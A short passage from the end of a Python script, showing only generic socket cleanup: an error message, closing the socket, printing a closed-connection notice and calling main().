            print(f"[-] Error: {e}")
            break

    s.close()
    print("[-] Connection closed.")

if __name__ == "__main__":
    main()